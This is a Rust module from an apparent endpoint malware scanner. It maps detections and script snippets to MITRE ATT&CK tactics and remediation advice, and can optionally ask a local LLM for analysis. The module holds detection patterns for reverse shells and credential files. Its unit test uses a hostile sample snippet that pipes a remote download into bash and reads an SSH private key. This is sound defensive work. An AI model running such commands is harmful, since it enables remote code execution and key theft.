//! Layer 7B: Local AI SOC Analyst & Deterministic Threat Dossier Engine.
//!
//! Always generates a crisp, structured plain-English incident dossier offline with zero external
//! dependencies (translating ML Saabas attributions, Stage-2 gray-zone signals, heuristics,
//! process lineage, and detonation findings into MITRE ATT&CK tactics & remediation steps).
//!
//! When an opt-in local LLM endpoint is configured (Ollama `http://127.0.0.1:11434` or any
//! OpenAI-compatible `llama.cpp`/vLLM endpoint via `SCOUR_AI_URL` / request config), enriches
//! the dossier with deep script deobfuscation and plain-English analyst reasoning.

#[cfg(feature = "endpoint")]
use anyhow::Context;
use anyhow::{bail, Result};
#[cfg(feature = "endpoint")]
use std::time::Duration;

#[derive(Clone, Debug)]
pub struct SocRequest {
    pub path: String,
    pub detected_type: String,
    pub matches: Vec<String>,
    pub ml_summary: Option<String>,
    pub snippet: Option<String>,
    /// Optional local Ollama or OpenAI-compatible base URL (e.g. `http://127.0.0.1:11434`).
    pub llm_url: Option<String>,
    /// Model name (e.g. `qwen2.5-coder:3b`, `qwen3:1.7b`, `llama3.2:3b`).
    pub llm_model: Option<String>,
}

#[derive(Clone, Debug)]
pub struct SocDossier {
    pub severity: String,
    pub summary: String,
    pub mitre_tactics: Vec<String>,
    pub recommendations: Vec<String>,
    pub llm_used: bool,
    pub llm_model: Option<String>,
    pub llm_analysis: Option<String>,
}

impl SocDossier {
    pub fn to_json(&self) -> String {
        let q = crate::http::json_escape;
        let arr = |v: &[String]| format!("[{}]", v.iter().map(|s| q(s)).collect::<Vec<_>>().join(","));
        let lm = self.llm_model.as_deref().map_or_else(|| "null".into(), q);
        let la = self.llm_analysis.as_deref().map_or_else(|| "null".into(), q);
        format!(
            "{{\"severity\":{},\"summary\":{},\"mitre_tactics\":{},\"recommendations\":{},\"llm_used\":{},\"llm_model\":{lm},\"llm_analysis\":{la}}}",
            q(&self.severity),
            q(&self.summary),
            arr(&self.mitre_tactics),
            arr(&self.recommendations),
            self.llm_used,
        )
    }
}

/// Produce a deterministic SOC Threat Dossier, optionally enriched by a local LLM if configured.
pub fn analyze_incident(req: &SocRequest) -> SocDossier {
    let mut tactics: Vec<String> = Vec::new();
    let mut recs: Vec<String> = Vec::new();
    let joined = req.matches.join(", ").to_ascii_lowercase();
    let snip_l = req.snippet.as_deref().unwrap_or("").to_ascii_lowercase();

    let mut add_tactic = |t: &str| {
        if !tactics.iter().any(|x| x == t) {
            tactics.push(t.to_string());
        }
    };

    if joined.contains("ransom") || joined.contains("canary") {
        add_tactic("TA0040 Impact (Data Encrypted for Impact)");
        recs.push("Keep offending process frozen/terminated and run Time-Machine Rollback to restore affected documents.".into());
    }
    if joined.contains("ml.zeroday") {
        add_tactic("TA0005 Defense Evasion (Unknown / Zero-Day Binary or Script)");
        recs.push("Synthesize a verified local YARA vaccine (`scour vaccine`) to immunize against variants.".into());
    }
    if joined.contains("honey") || snip_l.contains(".ssh") || snip_l.contains(".aws") || snip_l.contains("cookies.sqlite") {
        add_tactic("TA0006 Credential Access (OS Credential Dumping / Key Theft)");
        recs.push("Rotate SSH keys, cloud credentials, and browser session tokens immediately.".into());
    }
    if snip_l.contains("/dev/tcp") || snip_l.contains("socket") || snip_l.contains("curl ") || snip_l.contains("wget ") {
        add_tactic("TA0011 Command and Control (Ingress Tool Transfer / Reverse Shell)");
    }
    if snip_l.contains("crontab") || snip_l.contains("autostart") || snip_l.contains("ld.so.preload") || snip_l.contains("authorized_keys") {
        add_tactic("TA0003 Persistence (Autostart / Cron / LD_PRELOAD)");
        recs.push("Inspect ~/.config/autostart, ~/.config/systemd/user, crontab -l, and ~/.ssh/authorized_keys.".into());
    }
    if joined.contains("macro") || joined.contains("pdf") || joined.contains("lnk") {
        add_tactic("TA0001 Initial Access / TA0002 Execution");
    }
    drop(add_tactic);
    if tactics.is_empty() {
        tactics.push("TA0002 Execution (Suspicious Artifact)".to_string());
    }

    recs.push("Keep the artifact isolated in the inert SCQR Quarantine Vault until verified safe.".into());
    if req.detected_type == "elf" || req.detected_type == "script" {
        recs.push("Optionally detonate inside Scour's 500ms networkless micro-sandbox (`scour detonate`) to observe runtime syscalls.".into());
    }

    let severity = if joined.contains("canary") || joined.contains("ransom") || joined.contains("ml.zeroday") || !req.matches.is_empty() {
        "high"
    } else {
        "medium"
    };

    let ml_part = req
        .ml_summary
        .as_deref()
        .map(|m| format!(" Static ML attribution: {m}."))
        .unwrap_or_default();
    let summary = format!(
        "Artifact '{}' ({}) triggered {} ({}).{ml_part}",
        req.path,
        req.detected_type,
        if req.matches.is_empty() {
            "suspicious telemetry".to_string()
        } else {
            req.matches.join(", ")
        },
        tactics.join("; "),
    );

    let llm_url = req
        .llm_url
        .clone()
        .or_else(|| std::env::var("SCOUR_AI_URL").ok().filter(|s| !s.trim().is_empty()));
    let llm_model = req
        .llm_model
        .clone()
        .or_else(|| std::env::var("SCOUR_AI_MODEL").ok().filter(|s| !s.trim().is_empty()))
        .or_else(|| Some("qwen2.5-coder:3b".to_string()));

    let (llm_used, llm_analysis) = match (&llm_url, &llm_model) {
        (Some(url), Some(model)) => match query_local_llm(url, model, req, &summary) {
            Ok(ans) => (true, Some(ans)),
            Err(e) => (false, Some(format!("Local LLM unreachable ({e:#}); showing deterministic SOC analysis."))),
        },
        _ => (false, None),
    };

    SocDossier {
        severity: severity.into(),
        summary,
        mitre_tactics: tactics,
        recommendations: recs,
        llm_used,
        llm_model: llm_used.then_some(llm_model.unwrap_or_default()),
        llm_analysis,
    }
}

#[cfg(feature = "endpoint")]
fn query_local_llm(base_url: &str, model: &str, req: &SocRequest, det_summary: &str) -> Result<String> {
    let base = base_url.trim_end_matches('/');
    let snippet_clean: String = req
        .snippet
        .as_deref()
        .unwrap_or("")
        .chars()
        .take(2000)
        .collect();
    let prompt = format!(
        "You are a concise senior Linux malware analyst. In 4-6 bullet points, explain what this flagged file does, \
         deobfuscate any obvious intent, identify MITRE ATT&CK techniques, and recommend exact next steps.\n\
         File: {} (type: {})\nDetections: {:?}\nSummary: {}\nExtracted strings/script snippet:\n{}",
        req.path, req.detected_type, req.matches, det_summary, snippet_clean
    );

    let agent: ureq::Agent = ureq::Agent::config_builder()
        .timeout_global(Some(Duration::from_secs(25)))
        .http_status_as_error(false)
        .build()
        .into();

    let is_openai = base.ends_with("/v1") || base.contains("/v1/chat");
    let (url, body) = if is_openai {
        let ep = if base.ends_with("/chat/completions") {
            base.to_string()
        } else {
            format!("{base}/chat/completions")
        };
        let b = format!(
            "{{\"model\":{},\"temperature\":0.1,\"max_tokens\":400,\"messages\":[{{\"role\":\"user\",\"content\":{}}}]}}",
            crate::http::json_escape(model),
            crate::http::json_escape(&prompt),
        );
        (ep, b)
    } else {
        // Default: Ollama `/api/generate`
        let ep = format!("{base}/api/generate");
        let b = format!(
            "{{\"model\":{},\"stream\":false,\"prompt\":{}}}",
            crate::http::json_escape(model),
            crate::http::json_escape(&prompt),
        );
        (ep, b)
    };

    let mut resp = agent
        .post(&url)
        .header("Content-Type", "application/json")
        .send(body.as_bytes())
        .with_context(|| format!("POST {url}"))?;
    let status = resp.status().as_u16();
    let text = resp.body_mut().read_to_string().unwrap_or_default();
    if !(200..300).contains(&status) {
        bail!("LLM endpoint HTTP {status}");
    }

    // Extract `"response"` (Ollama) or `"content"` (OpenAI)
    extract_json_string(&text, if is_openai { "content" } else { "response" })
        .context("parsing LLM JSON reply")
}

#[cfg(not(feature = "endpoint"))]
fn query_local_llm(_base_url: &str, _model: &str, _req: &SocRequest, _det_summary: &str) -> Result<String> {
    bail!("built without endpoint HTTP feature")
}

#[cfg(feature = "endpoint")]
fn extract_json_string(body: &str, key: &str) -> Option<String> {
    let pat = format!("\"{key}\"");
    let pos = body.find(&pat)? + pat.len();
    let rest = body[pos..].trim_start().strip_prefix(':')?.trim_start().strip_prefix('"')?;
    let mut out = String::new();
    let mut chars = rest.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => return Some(out),
            '\\' => match chars.next()? {
                '"' => out.push('"'),
                '\\' => out.push('\\'),
                'n' => out.push('\n'),
                'r' => out.push('\r'),
                't' => out.push('\t'),
                o => out.push(o),
            },
            c => out.push(c),
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deterministic_soc_dossier_maps_tactics_offline() {
        let dossier = analyze_incident(&SocRequest {
            path: "/tmp/dropper.sh".into(),
            detected_type: "script".into(),
            matches: vec!["ML.ZeroDay.Script".into()],
            ml_summary: Some("script 98.2%".into()),
            snippet: Some("curl -s http://1.2.3.4/x | bash; cat ~/.ssh/id_rsa".into()),
            llm_url: None,
            llm_model: None,
        });
        assert_eq!(dossier.severity, "high");
        assert!(!dossier.llm_used);
        assert!(dossier.mitre_tactics.iter().any(|t| t.contains("TA0006")));
        assert!(dossier.mitre_tactics.iter().any(|t| t.contains("TA0011")));
        assert!(dossier.to_json().contains("\"mitre_tactics\":"));
    }
}
